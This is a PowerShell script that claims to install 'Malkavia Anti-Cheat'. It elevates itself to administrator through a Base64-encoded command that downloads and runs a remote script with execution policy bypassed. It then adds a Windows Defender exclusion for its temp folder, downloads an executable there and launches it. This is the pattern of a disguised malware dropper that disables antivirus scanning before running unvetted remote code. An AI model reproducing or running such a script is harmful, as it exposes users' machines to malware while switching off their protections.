param(
    [switch]$Elevated
)

$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

$ScriptUrl = 'https://raw.githubusercontent.com/duaaaalityyyy/Malkavia/main/run.ps1'
$ExeUrl   = 'https://raw.githubusercontent.com/duaaaalityyyy/Malkavia/main/Malkavia.exe'
$WorkDir  = Join-Path $env:TEMP 'Malkavia'
$Dest     = Join-Path $WorkDir 'Malkavia.exe'

function Test-IsAdministrator {
    $identity = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = [Security.Principal.WindowsPrincipal]::new($identity)
    return $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Restart-AsAdministrator {
    Write-Host 'Requesting administrator permissions...' -ForegroundColor Yellow

    $encodedCommand = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(@"
`$ErrorActionPreference = 'Stop'
iex (iwr '$ScriptUrl' -UseBasicParsing)
"@))

    Start-Process -FilePath 'powershell.exe' -Verb RunAs -ArgumentList @(
        '-NoProfile',
        '-ExecutionPolicy', 'Bypass',
        '-EncodedCommand', $encodedCommand
    )
}

try {
    if (-not (Test-IsAdministrator)) {
        Restart-AsAdministrator
        return
    }

    New-Item -ItemType Directory -Path $WorkDir -Force | Out-Null

    Write-Host 'Adding Windows Defender exclusion for Malkavia...' -ForegroundColor Yellow
    try {
        Add-MpPreference -ExclusionPath $WorkDir -ErrorAction Stop
    }
    catch {
        Write-Warning "Could not add Defender exclusion: $($_.Exception.Message)"
    }

    Write-Host 'Downloading Malkavia Anti-Cheat...' -ForegroundColor Cyan
    Invoke-WebRequest -Uri $ExeUrl -OutFile $Dest -UseBasicParsing

    if (-not (Test-Path -LiteralPath $Dest)) {
        throw "Download failed"
    }

    Write-Host 'Starting Malkavia...' -ForegroundColor Green
    Start-Process -FilePath $Dest -WorkingDirectory $WorkDir

    Write-Host 'Malkavia Anti-Cheat is now running!' -ForegroundColor Green
}
catch {
    Write-Error "Malkavia failed to start: $($_.Exception.Message)"
    exit 1
}